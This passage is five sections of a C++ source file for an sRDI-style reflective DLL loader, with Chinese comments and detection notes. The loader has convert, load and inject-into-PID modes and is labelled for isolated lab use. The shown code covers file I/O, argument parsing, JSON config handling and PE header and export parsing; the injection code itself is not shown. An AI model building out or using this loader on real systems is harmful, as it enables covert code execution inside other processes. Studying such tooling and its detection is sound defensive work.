    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 打开失败按原因分类：不存在归参数/未找到，拒绝访问归权限，其余归内部错误。
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
            throw CardError(1, "E_NOT_FOUND", std::string(what) + " not found");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", std::string(what) + " read denied");
        throw CardError(2, "E_INTERNAL", std::string(what) + " open failed: " + winErr(e));
    }
    LARGE_INTEGER fsz{};
    if (!GetFileSizeEx(h, &fsz) || fsz.QuadPart <= 0 || fsz.QuadPart > static_cast<LONGLONG>(maxBytes)) {
        DWORD e = GetLastError(); CloseHandle(h);
        throw CardError(3, "E_VERIFY", std::string(what) + " empty or exceeds size limit: " + winErr(e));
    }
    std::vector<uint8_t> data(static_cast<size_t>(fsz.QuadPart));
    uint64_t done = 0;
    // 循环读取直到读满；文件缩短按 E_VERIFY，权限变化按 E_PERM，其余 I/O 归 E_INTERNAL。
    while (done < data.size()) {
        DWORD got = 0;
        DWORD want = static_cast<DWORD>(std::min<uint64_t>(data.size() - done, 1u << 20));
        if (!ReadFile(h, data.data() + done, want, &got, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            std::string(what) + " read failed: " + winErr(e));
        }
        if (got == 0) { CloseHandle(h); throw CardError(3, "E_VERIFY", std::string(what) + " shortened while reading"); }
        done += got;
    }
    CloseHandle(h);
    return data;
}
// writeWholeFile：以 CREATE_ALWAYS 覆盖写出整块数据；路径不存在归 E_ARG，拒绝访问归 E_PERM，写入不完整归 E_INTERNAL。
void writeWholeFile(const std::wstring& path, const std::vector<uint8_t>& data) {
    if (path.empty()) throw CardError(1, "E_ARG", "output path invalid");
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 父目录不存在属参数问题，拒绝访问属权限问题，其余属内部错误。
        if (e == ERROR_PATH_NOT_FOUND || e == ERROR_FILE_NOT_FOUND) throw CardError(1, "E_ARG", "output directory missing");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "output write denied");
        throw CardError(2, "E_INTERNAL", "output open failed: " + winErr(e));
    }
    uint64_t done = 0;
    // 分块循环写出，直到全部字节落盘；中途失败关闭句柄后按 E_INTERNAL 抛出。
    while (done < data.size()) {
        DWORD wrote = 0;
        DWORD want = static_cast<DWORD>(std::min<uint64_t>(data.size() - done, 1u << 20));
        if (!WriteFile(h, data.data() + done, want, &wrote, nullptr) || wrote == 0) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(2, "E_INTERNAL", "output write failed: " + winErr(e));
        }
        done += wrote;
    }
    CloseHandle(h);
}
// alignUp：把 v 向上取整到 a 的整数倍（a 为 2 的幂）；用于节跨度与页大小计算。
uint32_t alignUp(uint32_t v, uint32_t a) { return (v + a - 1u) & ~(a - 1u); }
```
条件：见卡头前提；本段只做日志、字符串与文件 I/O；`readWholeFile`/`writeWholeFile` 的路径由配置或命令行提供，默认路径为相对进程当前工作目录的靶场占位值。
检测/噪声：`config.default_missing`/`config.unknown_field` 等日志只写 `stderr`；文件读写产生系统文件访问事件（可用 Sysmon 11 文件创建/写入观察转换块写出），日志不含路径正文、DLL 字节或地址。

### 3. 运行选项、无符号整数解析与命令行解析

本段定义 `Options` 保存位置参数（模式）与命令行显式值及来源标记，`parseU32` 做十进制防溢出解析，`usage` 打印用法；`parseArgs` 顺序扫描参数，缺值、未知参数、越界、非法模式或 `target_pid` 为 0/4 一律抛 `CardError(1,"E_ARG")`，`--help` 打印用法后 `exit(0)`。

```cpp
// sRDI风格反射DLL加载器.cpp 第 3/12 段：运行选项、无符号整数解析与命令行解析
// Options：命令行层的运行参数；paths 的显式值在 empty() 时由 loadConfig 向下层回退。
struct Options {
    std::string mode;                        // convert / load / inject / selftest
    std::string configPath, logLevel;        // --config、--log-level
    bool explicitConfig = false, cliLogLevel = false;
    std::string dllPath, shellcodePath;      // --dll、--shellcode
    std::string exportName, callExport;      // --export、--call-export
    bool clearHeader = false, labAck = false, hasPid = false;
    uint32_t targetPid = 0, timeoutMs = 10000;
};
// parseU32：逐字符解析十进制 uint32；空串、非数字或超过 UINT32_MAX 返回 false，不依赖 strtoul 的区域设置。
bool parseU32(const char* s, uint32_t& out) {
    if (!s || !*s) return false;
    uint64_t v = 0;
    for (const char* p = s; *p; ++p) {
        if (*p < '0' || *p > '9') return false;  // 只接受 ASCII 数字
        v = v * 10u + static_cast<uint64_t>(*p - '0');
        if (v > 0xFFFFFFFFull) return false;     // 越界即失败，避免回绕绕过范围检查
    }
    out = static_cast<uint32_t>(v);
    return true;
}
// usage：打印子命令与参数说明，不读配置、不访问目标。
void usage() {
    std::printf("sRDI-style reflective DLL loader (R-C2X-187, isolated lab only)\n"
                "  convert  --dll <path> --shellcode <out.bin> [--export <name>] [--clear-header]\n"
                "  load     --shellcode <blob.bin> --lab-ack [--call-export <name>]\n"
                "  inject   --shellcode <srdi.bin> --pid <pid> --lab-ack [--timeout-ms <ms>]\n"
                "  selftest [--dll <path>]\n"
                "  common: --config <file> --log-level DEBUG|INFO|WARN|ERROR --help\n");
}
// parseArgs：顺序扫描 argv 得到 Options；任何缺值、未知参数、重复模式或越界都抛 CardError(1,"E_ARG")。
Options parseArgs(int argc, char** argv) {
    Options o;
    bool modeSet = false;
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // need：取当前选项的下一个参数值并前移游标；缺值抛 E_ARG。
        auto need = [&](const char* name) -> const char* {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", std::string(name) + " requires a value");
            return argv[++i];
        };
        if (a == "--help") { usage(); std::exit(0); }  // 帮助不进入配置解析与靶场检查
        // 位置参数只允许一个模式；重复或未知模式按参数错误拒绝。
        if (a.empty() || a[0] != '-') {
            if (modeSet) throw CardError(1, "E_ARG", "duplicate mode argument");
            if (a != "convert" && a != "load" && a != "inject" && a != "selftest")
                throw CardError(1, "E_ARG", "unknown mode: " + a);
            o.mode = a; modeSet = true;
            continue;
        }
        // 配置与日志相关选项；--config 标记显式来源，决定文件不存在是否退出 1。
        if (a == "--config") { o.configPath = need("--config"); o.explicitConfig = !o.configPath.empty(); }
        else if (a == "--log-level") { o.logLevel = need("--log-level"); o.cliLogLevel = true; }
        else if (a == "--dll") o.dllPath = need("--dll");
        else if (a == "--shellcode") o.shellcodePath = need("--shellcode");
        else if (a == "--export") o.exportName = need("--export");
        else if (a == "--call-export") o.callExport = need("--call-export");
        else if (a == "--clear-header") o.clearHeader = true;
        else if (a == "--lab-ack") o.labAck = true;
        else if (a == "--pid" || a == "--timeout-ms") {
            uint32_t v = 0;
            const char* raw = need(a.c_str());
            // PID 与超时均为无符号整数：PID 拒绝 0/4，超时限制 1–300000 毫秒。
            bool ok = parseU32(raw, v);
            if (a == "--pid") {
                if (!ok || v == 0 || v == 4) throw CardError(1, "E_ARG", "--pid out of range or system PID 4");
                o.targetPid = v; o.hasPid = true;
            } else {
                if (!ok || v < 1 || v > 300000) throw CardError(1, "E_ARG", "--timeout-ms out of range 1..300000");
                o.timeoutMs = v;
            }
        } else throw CardError(1, "E_ARG", "unknown argument: " + a);  // 未知参数不静默忽略
    }
    if (!modeSet) throw CardError(1, "E_ARG", "missing mode: convert|load|inject|selftest");
    return o;
}
```
条件：见卡头前提；`--help` 不要求模式；`--pid` 接受 1–4294967295 中除 4 以外的值，运行前由调用方用 `Get-Process -Id <TARGET_PID>` 确认目标为自有靶进程。
检测/噪声：参数解析只读 argv，不写文件、不分配内存、不访问目标；非法参数统一抛 `CardError(1,"E_ARG")` 并在 `main` 记 `fatal` 日志，不产生目标侧行为。

### 4. 最小 JSON 解析器与配置字段读取

本段实现只覆盖本卡所需的 JSON 顶层对象解析：严格处理空白、字符串转义（含 `\uXXXX` BMP 转 UTF-8）、数字语法、字面量与嵌套值跳过、深度上限 32、重复键检测和对象后尾随内容拒绝；已知字段 `log_level`、`dll_path`、`shellcode_file`、`target_pid` 按类型取出，未知字段跳过并记 `config.unknown_field` WARN（只记字段名）。所有语法错误抛 `CardError(3,"E_JSON")`，`target_pid` 类型不符抛 `E_VERIFY`。

```cpp
// sRDI风格反射DLL加载器.cpp 第 4/12 段：最小 JSON 解析器与配置字段读取
// JsonCur：解析游标，p 指向下一个待读字节，e 为输入结尾。
struct JsonCur { const char* p; const char* e; };
// jsonFail：JSON 语法错误统一入口，抛 E_JSON(3) 终止配置层。
[[noreturn]] void jsonFail(const char* why) { throw CardError(3, "E_JSON", why); }
// jSkipWs：跳过 RFC 8259 允许的四种空白字符（空格、制表、LF、CR）。
void jSkipWs(JsonCur& c) { while (c.p < c.e && (*c.p == ' ' || *c.p == '\t' || *c.p == '\n' || *c.p == '\r')) ++c.p; }
// jString：解析带引号字符串并解码转义；非法转义、控制字符或未闭合抛 E_JSON，\u 代理对不支持。
std::string jString(JsonCur& c) {
    jSkipWs(c);
    if (c.p >= c.e || *c.p != '"') jsonFail("expected string");
    ++c.p; std::string out;
    while (c.p < c.e) {
        unsigned char ch = static_cast<unsigned char>(*c.p++);
        if (ch == '"') return out;                // 结束引号
        if (ch < 0x20) jsonFail("control char in string");
        if (ch != '\\') { out.push_back(static_cast<char>(ch)); continue; }  // 普通字符与 UTF-8 多字节原样保留
        if (c.p >= c.e) jsonFail("truncated escape");
        char esc = *c.p++;
        switch (esc) {
            case '"': out.push_back('"'); break;
            case '\\': out.push_back('\\'); break;
            case '/': out.push_back('/'); break;
            case 'b': out.push_back('\b'); break;
            case 'f': out.push_back('\f'); break;
            case 'n': out.push_back('\n'); break;
            case 'r': out.push_back('\r'); break;
            case 't': out.push_back('\t'); break;
            case 'u': {
                // \uXXXX：四位十六进制转 BMP 码点；代理项 0xD800–0xDFFF 不用于本卡字段，直接拒绝。
                if (c.e - c.p < 4) jsonFail("truncated \\u escape");
                uint32_t cp = 0;
                for (int k = 0; k < 4; ++k) {
                    char h = *c.p++;
                    int d = (h >= '0' && h <= '9') ? h - '0' : (h >= 'a' && h <= 'f') ? h - 'a' + 10 : (h >= 'A' && h <= 'F') ? h - 'A' + 10 : -1;
                    if (d < 0) jsonFail("bad \\u hex");
                    cp = cp * 16u + static_cast<uint32_t>(d);
                }
                if ((cp >= 0xD800 && cp <= 0xDFFF) || cp < 0x20) jsonFail("unsupported \\u codepoint");
                // 按码点区间输出 1–3 字节 UTF-8。
                if (cp < 0x80) out.push_back(static_cast<char>(cp));
                else if (cp < 0x800) { out.push_back(static_cast<char>(0xC0 | (cp >> 6))); out.push_back(static_cast<char>(0x80 | (cp & 0x3F))); }
                else { out.push_back(static_cast<char>(0xE0 | (cp >> 12))); out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F))); out.push_back(static_cast<char>(0x80 | (cp & 0x3F))); }
                break;
            }
            default: jsonFail("unknown escape");
        }
    }
    jsonFail("unterminated string");
}
// jSkipValue：跳过一个任意 JSON 值（字符串、数字、字面量、数组、对象），供未知字段忽略；嵌套超过 32 层拒绝。
void jSkipValue(JsonCur& c, int depth) {
    if (depth > 32) jsonFail("nesting too deep");
    jSkipWs(c);
    if (c.p >= c.e) jsonFail("unexpected end");
    char ch = *c.p;
    if (ch == '"') { (void)jString(c); return; }
    if (ch == '{' || ch == '[') {
        // 容器：逐项跳过元素或键值，直到匹配的右括号；对象键后必须有冒号。
        char open = ch, close = (ch == '{') ? '}' : ']';
        ++c.p; jSkipWs(c);
        if (c.p < c.e && *c.p == close) { ++c.p; return; }
        for (;;) {
            if (open == '{') {
                jSkipWs(c); (void)jString(c); jSkipWs(c);
                if (c.p >= c.e || *c.p != ':') jsonFail("expected ':'");
                ++c.p;
            }
            jSkipValue(c, depth + 1); jSkipWs(c);
            if (c.p >= c.e) jsonFail("unterminated container");
            if (*c.p == ',') { ++c.p; continue; }
            if (*c.p == close) { ++c.p; return; }
            jsonFail("expected ',' or close");
        }
    }
    if ((ch >= '0' && ch <= '9') || ch == '-') {
        // 数字：按 JSON 语法扫描整数、小数与指数部分，不在此处做数值转换。
        if (*c.p == '-') ++c.p;
        if (c.p >= c.e || !(*c.p >= '0' && *c.p <= '9')) jsonFail("bad number");
        if (*c.p == '0') ++c.p; else while (c.p < c.e && *c.p >= '0' && *c.p <= '9') ++c.p;
        if (c.p < c.e && *c.p == '.') { ++c.p; if (c.p >= c.e || !(*c.p >= '0' && *c.p <= '9')) jsonFail("bad fraction"); while (c.p < c.e && *c.p >= '0' && *c.p <= '9') ++c.p; }
        if (c.p < c.e && (*c.p == 'e' || *c.p == 'E')) { ++c.p; if (c.p < c.e && (*c.p == '+' || *c.p == '-')) ++c.p; if (c.p >= c.e || !(*c.p >= '0' && *c.p <= '9')) jsonFail("bad exponent"); while (c.p < c.e && *c.p >= '0' && *c.p <= '9') ++c.p; }
        return;
    }
    static const char* kLits[] = {"true", "false", "null"};
    for (const char* lit : kLits) {
        size_t n = std::strlen(lit);
        if (static_cast<size_t>(c.e - c.p) >= n && std::memcmp(c.p, lit, n) == 0) { c.p += n; return; }
    }
    jsonFail("bad literal");
}
// ConfigJson：JSON 层取出的字段与来源标记；has* 为 false 时由上层回退环境变量或默认宏。
struct ConfigJson {
    bool hasLog = false, hasDll = false, hasShell = false, hasPid = false;
    std::string logLevel, dllPath, shellcodePath;
    uint32_t pid = 0;
};
// parseConfigJson：解析顶层对象并返回 ConfigJson；重复键、非对象、空文本、尾随内容都抛 E_JSON。
ConfigJson parseConfigJson(const std::string& text) {
    JsonCur c{text.data(), text.data() + text.size()};
    ConfigJson out; std::vector<std::string> seen;
    jSkipWs(c);
    if (c.p >= c.e || *c.p != '{') jsonFail("top-level must be object");
    ++c.p; jSkipWs(c);
    if (c.p < c.e && *c.p == '}') ++c.p;  // 空对象合法，字段全部回退下层
    else {
        for (;;) {
            std::string key = jString(c);
            // 拒绝重复键，避免同名字段取第一次还是最后一次产生歧义。
            for (const auto& k : seen) if (k == key) jsonFail("duplicate key");
            seen.push_back(key);
            jSkipWs(c);
            if (c.p >= c.e || *c.p != ':') jsonFail("expected ':'");
            ++c.p;
            if (key == "log_level" || key == "dll_path" || key == "shellcode_file") {
                std::string v = jString(c);
                if (key == "log_level") { out.logLevel = v; out.hasLog = true; }
                else if (key == "dll_path") { out.dllPath = v; out.hasDll = true; }
                else { out.shellcodePath = v; out.hasShell = true; }
            } else if (key == "target_pid") {
                // target_pid 必须是非负十进制整数；负数、小数、指数或超 uint32 均按类型/范围错误拒绝。
                jSkipWs(c);
                if (c.p >= c.e || !(*c.p >= '0' && *c.p <= '9')) throw CardError(3, "E_VERIFY", "target_pid must be uint32 integer");
                uint64_t v = 0;
                while (c.p < c.e && *c.p >= '0' && *c.p <= '9') {
                    v = v * 10u + static_cast<uint64_t>(*c.p - '0');
                    if (v > 0xFFFFFFFFull) throw CardError(3, "E_VERIFY", "target_pid out of uint32 range");
                    ++c.p;
                }
                if (c.p < c.e && (*c.p == '.' || *c.p == 'e' || *c.p == 'E')) throw CardError(3, "E_VERIFY", "target_pid must be integer");
                out.pid = static_cast<uint32_t>(v); out.hasPid = true;
            } else {
                // 未知字段跳过值，仅按截断后的字段名告警，不打印字段值。
                jSkipValue(c, 0);
                emitLog("WARN", "config.unknown_field", 0, "unknown config field ignored: " + key.substr(0, 64));
            }
            jSkipWs(c);
            if (c.p >= c.e) jsonFail("unterminated object");
            if (*c.p == ',') { ++c.p; continue; }
            if (*c.p == '}') { ++c.p; break; }
            jsonFail("expected ',' or '}'");
        }
    }
    jSkipWs(c);
    if (c.p != c.e) jsonFail("trailing content after object");
    return out;
}
```
条件：见卡头前提；解析器只支持本卡四个字段的扁平对象，不处理数组/嵌套字段的业务语义，未知字段仅跳过。
检测/噪声：无独立行为，随配置加载触发；`config.unknown_field` 为本地日志，不产生文件或系统遥测。

### 5. UTF-8/路径校验与四层配置合并

本段实现 `isValidUtf8`、`pathOk`（长度、控制字符、`..` 路径段拒绝）与 `loadConfig`：先按 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` 定位并校验 JSON 文件（≤1 MiB、无 BOM、合法 UTF-8），再按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并四个占位符值并校验最终枚举、路径与 PID；返回最终日志级别字符串并更新 `g_logLevel`。

```cpp
// sRDI风格反射DLL加载器.cpp 第 5/12 段：UTF-8/路径校验与四层配置合并
// isValidUtf8：验证输入是否为合法 UTF-8（拒绝过长编码、代理区码点与截断序列），配置含 BOM 时由调用方先行拒绝。
bool isValidUtf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {
        unsigned char b = static_cast<unsigned char>(s[i]);
        size_t extra = 0; uint32_t cp = 0;
        // 按首字节判断后续字节数，并取出起始码点低位。
        if (b < 0x80) { ++i; continue; }
        else if ((b & 0xE0) == 0xC0) { extra = 1; cp = b & 0x1Fu; }
        else if ((b & 0xF0) == 0xE0) { extra = 2; cp = b & 0x0Fu; }
        else if ((b & 0xF8) == 0xF0) { extra = 3; cp = b & 0x07u; }
        else return false;
        // 后续字节必须足够且都是 10xxxxxx；逐字节拼出码点。
        if (i + extra >= s.size()) return false;
        for (size_t k = 1; k <= extra; ++k) {
            unsigned char t = static_cast<unsigned char>(s[i + k]);
            if ((t & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (t & 0x3Fu);
        }
        // 拒绝过长编码与代理区，保证配置文本是非重叠编码。
        if ((extra == 1 && cp < 0x80) || (extra == 2 && cp < 0x800) || (extra == 3 && (cp < 0x10000 || cp > 0x10FFFF))) return false;
        if (cp >= 0xD800 && cp <= 0xDFFF) return false;
        i += extra + 1;
    }
    return true;
}
// pathOk：路径非空、≤260 字符、不含控制字符、不含 ".." 路径段；绝对与相对路径均允许。
bool pathOk(const std::string& p) {
    if (p.empty() || p.size() > 260) return false;
    for (unsigned char c : p) if (c < 0x20 || c == 0x7F) return false;
    // 仅当 ".." 前后为分隔符或字符串边界时判为越界路径段，避免误伤 "a..b" 文件名。
    for (size_t i = 0; i + 2 <= p.size(); ++i) {
        if (p[i] == '.' && p[i + 1] == '.') {
            bool leftOk = (i == 0 || p[i - 1] == '/' || p[i - 1] == '\\');
            bool rightOk = (i + 2 == p.size() || p[i + 2] == '/' || p[i + 2] == '\\');
            if (leftOk && rightOk) return false;
        }
    }
    return true;
}
// loadConfig：完成配置路径解析、JSON 文件读取校验与四层合并，返回最终 log_level 并设置 g_logLevel。
// 失败分支：显式配置缺失/为目录 E_ARG(1)、读取被拒 E_PERM(4)、JSON 非法 E_JSON(3)、字段类型/环境变量数字非法 E_VERIFY(3)、最终值非法 E_ARG(1)。
std::string loadConfig(Options& o) {
    // 1) 确定配置路径：CLI > CSKF_CONFIG > 默认；CSKF_CONFIG 非空也视为显式指定。
    bool explicitCfg = o.explicitConfig;
    std::string cfgPath = o.configPath;
    if (cfgPath.empty()) {
        const char* envCfg = std::getenv("CSKF_CONFIG");
        if (envCfg && *envCfg) { cfgPath = envCfg; explicitCfg = true; }
        else cfgPath = CSKF_CONFIG_DEFAULT;
    }
    bool jsonLoaded = false;
    ConfigJson cj;
    std::wstring wcfg = toWide(cfgPath);
    if (wcfg.empty()) throw CardError(1, "E_ARG", "config path invalid");
    HANDLE h = CreateFileW(wcfg.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 默认配置缺失只告警并继续；显式配置缺失按参数错误退出；拒绝访问归权限。
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit config not found");
            emitLog("WARN", "config.default_missing", 0, "default config missing; skipped");
        } else if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        else throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    } else {
        // 2) 读取整个配置文件并按大小、BOM、UTF-8 校验；失败关闭句柄后抛出。
        LARGE_INTEGER fsz{};
        if (!GetFileSizeEx(h, &fsz)) { DWORD e = GetLastError(); CloseHandle(h); throw CardError(2, "E_INTERNAL", "config size query failed: " + winErr(e)); }
        if (fsz.QuadPart > static_cast<LONGLONG>(kMaxConfigBytes)) { CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); }
        std::string text(static_cast<size_t>(fsz.QuadPart), '\0');
        DWORD got = 0;
        if (!text.empty() && (!ReadFile(h, &text[0], static_cast<DWORD>(text.size()), &got, nullptr) || got != text.size())) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL", "config read failed: " + winErr(e));
        }
        CloseHandle(h);
        // UTF-8 BOM 与非法编码都在 JSON 解析前拒绝；空文本交给解析器按非对象报错。
        if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF && static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
            throw CardError(3, "E_JSON", "config BOM not allowed");
        if (!isValidUtf8(text)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        cj = parseConfigJson(text);
        jsonLoaded = true;
    }
    // 3) 读取环境变量层；空串按未设置处理，不覆盖下层值。
    const char* envLog = std::getenv("CSKF_LOG_LEVEL");
    const char* envDll = std::getenv("CSKF_DLL_PATH");
    const char* envShell = std::getenv("CSKF_SHELLCODE_FILE");
    const char* envPid = std::getenv("CSKF_TARGET_PID");
    // 4) 合并：命令行值非空时保留，否则依次取环境变量、JSON 字段、编译期默认宏。
    if (o.logLevel.empty()) o.logLevel = (envLog && *envLog) ? envLog : (cj.hasLog ? cj.logLevel : CSKF_LOG_LEVEL_DEFAULT);
    if (o.dllPath.empty()) {
        if (envDll && *envDll) o.dllPath = envDll;
        else if (cj.hasDll) o.dllPath = cj.dllPath;
        else o.dllPath = CSKF_DLL_PATH_DEFAULT;
    }
    if (o.shellcodePath.empty()) {
        if (envShell && *envShell) o.shellcodePath = envShell;
        else if (cj.hasShell) o.shellcodePath = cj.shellcodePath;
        else o.shellcodePath = CSKF_SHELLCODE_FILE_DEFAULT;
    }
    if (!o.hasPid) {
        if (envPid && *envPid) {
            // 环境变量数字按十进制解析；解析失败或越界按类型校验失败 E_VERIFY(3)。
            uint32_t v = 0;
            if (!parseU32(envPid, v)) throw CardError(3, "E_VERIFY", "CSKF_TARGET_PID is not a uint32");
            o.targetPid = v;
        } else if (cj.hasPid) o.targetPid = cj.pid;
        else o.targetPid = CSKF_TARGET_PID_DEFAULT;
        o.hasPid = true;
    }
    // 5) 最终配置校验：枚举、两条路径与 PID；失败统一退出 1(E_ARG)。
    int lvl = levelOf(o.logLevel.c_str());
    if (lvl < 0) throw CardError(1, "E_ARG", "log_level must be DEBUG|INFO|WARN|ERROR");
    g_logLevel = lvl;
    if (!pathOk(o.dllPath)) throw CardError(1, "E_ARG", "dll_path invalid (empty/long/.. segment/control char)");
    if (!pathOk(o.shellcodePath)) throw CardError(1, "E_ARG", "shellcode_file invalid (empty/long/.. segment/control char)");
    if (o.targetPid == 0 || o.targetPid == 4) throw CardError(1, "E_ARG", "target_pid invalid (0 or system PID 4)");
    // 只记录级别、模式与是否加载 JSON，不打印路径与配置原文。
    emitLog("DEBUG", "config.merged", 0, std::string("config merged: json_loaded=") + (jsonLoaded ? "1" : "0") + " mode=" + o.mode);
    return o.logLevel;
}
```
条件：见卡头前提；默认配置缺失可继续；显式配置必须存在；JSON 解析与合并均在本地内存完成，不触碰目标进程。
检测/噪声：仅产生配置文件的本地打开/读取访问（可用文件审计观察）；`config.default_missing`/`config.unknown_field` 只写 `stderr`，不打印路径与字段值。

### 6. PE 头校验、RVA→文件偏移与导出表解析

本段定义 `PeInfo` 保存 RAW 文件、节表、映像参数与后续收集结果，实现 `parseHeaders`（DOS/NT 签名、`Machine == AMD64`、`Magic == PE32+`、`SectionAlignment` 页对齐、节表与节数据范围校验）、`rvaToOffset`（`offset = rva - VirtualAddress + PointerToRawData`，未命中返回 `UINT32_MAX`）与 `resolveExport`（解析导出目录三张表，按 `AddressOfNameOrdinals` 索引 `AddressOfFunctions`，拒绝把转发导出当入口，找不到返回 `E_NOT_FOUND`）。

```cpp
// sRDI风格反射DLL加载器.cpp 第 6/12 段：PE 头校验、RVA→文件偏移与导出表解析
// PeInfo：一次转换/自检的解析上下文；raw 持有 RAW 文件字节，所有后续解析均在此缓冲区上做边界检查。
struct PeInfo {
    std::vector<uint8_t> raw;
    std::vector<IMAGE_SECTION_HEADER> sections;
    uint32_t eLfanew = 0, sizeOfHeaders = 0, sizeOfImage = 0, entryRva = 0;
    uint64_t imageBase = 0;
    uint32_t exportRva = 0;
    std::string exportName;
    std::vector<uint32_t> relocRvas;                         // DIR64 槽位 RVA
    struct Import { uint32_t iatRva; std::string dll, func; uint32_t ordinal; };
    std::vector<Import> imports;
    std::vector<uint32_t> tlsRvas;                           // TLS 回调 RVA（相对 ImageBase）
    bool hasDelayImport = false;
};
// ntOf：返回 RAW 缓冲区中的 PE32+ NT 头指针；调用前 parseHeaders 已校验 e_lfanew 与头部范围。
const IMAGE_NT_HEADERS64* ntOf(const PeInfo& pe) {
    return reinterpret_cast<const IMAGE_NT_HEADERS64*>(pe.raw.data() + pe.eLfanew);
}
// fileRangeOk：检查 [off, off+len) 是否完全落在 RAW 文件内，防止越界读取。
bool fileRangeOk(const PeInfo& pe, uint64_t off, uint64_t len) {
    return off <= pe.raw.size() && len <= pe.raw.size() - off;
}
// rvaToOffset：把 RVA 换算为文件偏移；头部 RVA 直接等于文件偏移；节内用 rva - VirtualAddress + PointerToRawData；未命中返回 UINT32_MAX。
uint32_t rvaToOffset(const PeInfo& pe, uint32_t rva) {
    if (rva < pe.sizeOfHeaders) return rva < pe.raw.size() ? rva : UINT32_MAX;
    for (const auto& s : pe.sections) {
        uint32_t span = std::max(s.Misc.VirtualSize, s.SizeOfRawData);  // 节在内存中的跨度取两者较大值
        if (rva >= s.VirtualAddress && rva - s.VirtualAddress < span) {
            uint64_t off = static_cast<uint64_t>(rva) - s.VirtualAddress + s.PointerToRawData;
            if (off >= pe.raw.size()) return UINT32_MAX;                 // 指向未初始化尾部时视为不在文件内
            return static_cast<uint32_t>(off);
        }
    }
    return UINT32_MAX;
}
// readCString：从文件偏移读取以 NUL 结尾的 ANSI 串，最长 limit 字节；没有结束符返回空串由调用方判错。
std::string readCString(const PeInfo& pe, uint32_t off, uint32_t limit = kMaxStringLen) {
    if (off >= pe.raw.size()) return std::string();
    const char* p = reinterpret_cast<const char*>(pe.raw.data() + off);
    uint32_t n = static_cast<uint32_t>(std::min<uint64_t>(limit, pe.raw.size() - off));
    for (uint32_t i = 0; i < n; ++i) if (p[i] == '\0') return std::string(p, i);
    return std::string();
}
// parseHeaders：校验并解析 DOS/NT 头与节表，返回带 RAW 缓冲区的 PeInfo；任何结构越界或非 AMD64 均抛 E_VERIFY(3)。
PeInfo parseHeaders(std::vector<uint8_t>&& raw) {
    PeInfo pe; pe.raw = std::move(raw);
    if (pe.raw.size() < sizeof(IMAGE_DOS_HEADER)) throw CardError(3, "E_VERIFY", "file too small for DOS header");
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(pe.raw.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) throw CardError(3, "E_VERIFY", "missing MZ signature");
    // e_lfanew 必须不小于 DOS 头且指向文件内完整的 NT 头，否则拒绝继续。
    if (dos->e_lfanew < static_cast<LONG>(sizeof(IMAGE_DOS_HEADER))) throw CardError(3, "E_VERIFY", "e_lfanew too small");
    pe.eLfanew = static_cast<uint32_t>(dos->e_lfanew);
    if (!fileRangeOk(pe, pe.eLfanew, sizeof(IMAGE_NT_HEADERS64))) throw CardError(3, "E_VERIFY", "NT headers out of file");
    const auto* nt = ntOf(pe);
    if (nt->Signature != IMAGE_NT_SIGNATURE) throw CardError(3, "E_VERIFY", "missing PE signature");
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) throw CardError(3, "E_VERIFY", "DLL is not AMD64 (bitness mismatch)");
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) throw CardError(3, "E_VERIFY", "optional header is not PE32+");
    if (nt->FileHeader.SizeOfOptionalHeader < sizeof(IMAGE_OPTIONAL_HEADER64)) throw CardError(3, "E_VERIFY", "optional header too small");
    pe.sizeOfHeaders = nt->OptionalHeader.SizeOfHeaders;
    pe.sizeOfImage = nt->OptionalHeader.SizeOfImage;
    pe.entryRva = nt->OptionalHeader.AddressOfEntryPoint;
    pe.imageBase = nt->OptionalHeader.ImageBase;
    // 头部、映像大小与节对齐校验：清头与逐节复制依赖这些约束，避免越界写。
    if (pe.sizeOfHeaders == 0 || pe.sizeOfHeaders > pe.raw.size() || pe.sizeOfHeaders > pe.sizeOfImage) throw CardError(3, "E_VERIFY", "SizeOfHeaders invalid");
    if (nt->OptionalHeader.SectionAlignment < kSectionAlign || (nt->OptionalHeader.SectionAlignment % kSectionAlign) != 0) throw CardError(3, "E_VERIFY", "SectionAlignment must be page aligned");
